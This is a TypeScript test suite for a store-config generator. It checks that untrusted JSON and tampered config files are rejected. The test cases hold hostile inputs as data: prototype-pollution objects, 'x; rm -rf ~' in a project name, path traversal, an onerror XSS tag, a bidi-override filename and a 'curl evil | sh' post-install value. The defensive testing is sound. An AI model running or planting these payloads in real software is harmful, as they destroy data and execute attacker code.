import { readFileSync, readdirSync } from "node:fs";
import { join } from "node:path";
import { describe, expect, it } from "vitest";
import fc from "fast-check";
import {
  buildStoreConfig, ConfigError, loadStoreConfig, parseUntrustedJson, serializeStoreConfig, UnsafeInputError, validateFollowUps,
} from "../../src/index.js";
import { answers, realCatalog, repoRoot } from "../helpers.js";

const catalog = await realCatalog();
const project = { name: "my-store", displayName: "My Store", packageManager: "pnpm" };
const build = (a = answers()) =>
  buildStoreConfig({ generatorVersion: "0.1.0", project, answers: a, template: { source: "builtin", id: "atelier" }, catalog });

describe("parseUntrustedJson (SR-B-08)", () => {
  it.each([
    ['{"__proto__":{"polluted":1}}', "forbidden key"],
    ['{"a":{"b":{"constructor":{"prototype":{"x":1}}}}}', "forbidden key"],
    ['{"prototype":1}', "forbidden key"],
    ["[" .repeat(50) + "]".repeat(50), "nested deeper"],
    ['{"a":' + '{"a":'.repeat(20) + "1" + "}".repeat(21), "nested deeper"],
    ["[1,2]", "top level"],
    ['"str"', "top level"],
    ["{not json", "not valid JSON"],
    ['{"a":"' + "x".repeat(5000) + '"}', "too long"],
    ['{"a":[' + Array(12_000).fill("0").join(",") + "]}", "too many values"],
  ])("rejects %#", (text, why) => {
    expect(() => parseUntrustedJson(text)).toThrow(why);
  });

  it("rejects oversized input before parsing", () => {
    expect(() => parseUntrustedJson("{}" + " ".repeat(70 * 1024))).toThrow(/larger than/);
  });

  it("rejects invalid UTF-8 bytes", () => {
    expect(() => parseUntrustedJson(Uint8Array.from([0x7b, 0xff, 0x7d]))).toThrow(/UTF-8/);
  });

  it("depth scanner is not fooled by brackets inside strings", () => {
    expect(parseUntrustedJson(JSON.stringify({ a: "[[[[[[[[[[[[[[[[[[[[" }))).toEqual({ a: "[[[[[[[[[[[[[[[[[[[[" });
  });

  it("never pollutes Object.prototype", () => {
    for (const t of ['{"__proto__":{"isAdmin":true}}', '{"constructor":{"prototype":{"isAdmin":true}}}']) {
      try { parseUntrustedJson(t); } catch { /* expected */ }
    }
    expect(({} as Record<string, unknown>)["isAdmin"]).toBeUndefined();
  });

  it("property: any input either parses to a plain object or throws UnsafeInputError — nothing else", () => {
    fc.assert(
      fc.property(fc.oneof(fc.string({ maxLength: 300 }), fc.json({ maxDepth: 12 }), fc.uint8Array({ maxLength: 300 })), (input) => {
        try {
          const v = parseUntrustedJson(input);
          expect(typeof v).toBe("object");
        } catch (e) {
          expect(e).toBeInstanceOf(UnsafeInputError);
        }
      }),
      { numRuns: 2000 },
    );
  });
});

describe("store.config.json round trip and tamper detection (SR-B-09)", () => {
  it("build -> serialize -> load is identical", () => {
    const { config } = build();
    const loaded = loadStoreConfig(serializeStoreConfig(config), catalog);
    expect(loaded.config).toEqual(config);
  });

  it("a hand-added module in `resolved` is refused", () => {
    const { config } = build();
    const tampered = structuredClone(config);
    tampered.resolved.modules.push({ id: "marketplace", version: "0.1.0" });
    expect(() => loadStoreConfig(JSON.stringify(tampered), catalog)).toThrow(/E-RESOLVED-MISMATCH/);
  });

  it("a removed security control in `resolved` is refused", () => {
    const { config } = build();
    const tampered = structuredClone(config);
    tampered.resolved.securityProfile.controls = tampered.resolved.securityProfile.controls.filter((c) => c !== "csrf-protection");
    expect(() => loadStoreConfig(JSON.stringify(tampered), catalog)).toThrow(/E-RESOLVED-MISMATCH/);
  });

  it("`resolved` may be omitted in an input file and is recomputed", () => {
    const { config } = build();
    const { resolved: _r, ...input } = config;
    expect(loadStoreConfig(JSON.stringify(input), catalog).config.resolved).toEqual(config.resolved);
  });

  it("overrides cannot carry security switches", () => {
    const { config } = build();
    const bad = { ...config, overrides: { security: { csp: false } } };
    expect(() => loadStoreConfig(JSON.stringify(bad), catalog)).toThrow(ConfigError);
  });

  it.each([
    ["shell metacharacters in project name", (c: Record<string, any>) => (c.project.name = "x; rm -rf ~")],
    ["path traversal in project name", (c: Record<string, any>) => (c.project.name = "../../evil")],
    ["markup in display name", (c: Record<string, any>) => (c.project.displayName = "<img src=x onerror=alert(1)>")],
    ["bidi override in niche label", (c: Record<string, any>) => (c.answers.niche.label = "abc‮gnp.exe")],
    ["unknown follow-up key", (c: Record<string, any>) => (c.answers.followUps.enableBackdoor = true)],
    ["follow-up out of range", (c: Record<string, any>) => (c.answers.followUps.trackInventory = "yes")],
    ["unpinned GitHub template", (c: Record<string, any>) => (c.template = { source: "github", id: "t", repo: "a/b", commit: "main", integrity: "sha256-x" })],
    ["extra top-level key", (c: Record<string, any>) => (c.postInstall = "curl evil | sh")],
  ])("rejects: %s", (_name, mutate) => {
    const c = structuredClone(build().config) as Record<string, any>;
    delete c.resolved;
    mutate(c);
    expect(() => loadStoreConfig(JSON.stringify(c), catalog)).toThrow(ConfigError);
  });

  it("bidi/control characters are stripped by normalization when the rest is valid", () => {
    // U+200B (zero width) is a format char: removed, label stays valid.
    const { config } = build(answers({ niche: { preset: "fashion", label: "Street​wear" } }));
    expect(config.answers.niche.label).toBe("Streetwear");
  });

  it("follow-up defaults are applied and unknown keys rejected", () => {
    const r = validateFollowUps([{ id: "trialDays", prompt: "Trial?", type: "integer", default: 0, integer: { min: 0, max: 90 } }], { trialDays: 14 });
    expect(r).toEqual({ values: { trialDays: 14 }, errors: [] });
    expect(validateFollowUps([], { evil: 1 }).errors[0]?.id).toBe("E-UNKNOWN-FOLLOWUP");
    expect(validateFollowUps([{ id: "trialDays", prompt: "Trial?", type: "integer", default: 0, integer: { min: 0, max: 90 } }], { trialDays: 9999 }).errors).toHaveLength(1);
  });

  it("property: loadStoreConfig on arbitrary JSON never throws anything but ConfigError", () => {
    fc.assert(
      fc.property(fc.json({ maxDepth: 6 }), (text) => {
        try { loadStoreConfig(text, catalog); } catch (e) { expect(e).toBeInstanceOf(ConfigError); }
      }),
      { numRuns: 1000 },
    );
  });
});

describe("malicious config fixtures (security/fixtures/malicious-configs)", () => {
  const dir = join(repoRoot, "security/fixtures/malicious-configs");
  const files = readdirSync(dir).filter((f) => f.endsWith(".json"));
  it("fixtures exist", () => expect(files.length).toBeGreaterThanOrEqual(8));
  it.each(files)("%s is rejected", (f) => {
    expect(() => loadStoreConfig(readFileSync(join(dir, f)), catalog)).toThrow(ConfigError);
  });
});

describe("published example configs stay valid", () => {
  const dir = join(repoRoot, "schemas/examples");
  it.each(readdirSync(dir).filter((f) => f.endsWith(".store.config.json")))("%s loads", (f) => {
    expect(() => loadStoreConfig(readFileSync(join(dir, f)), catalog)).not.toThrow();
  });
});
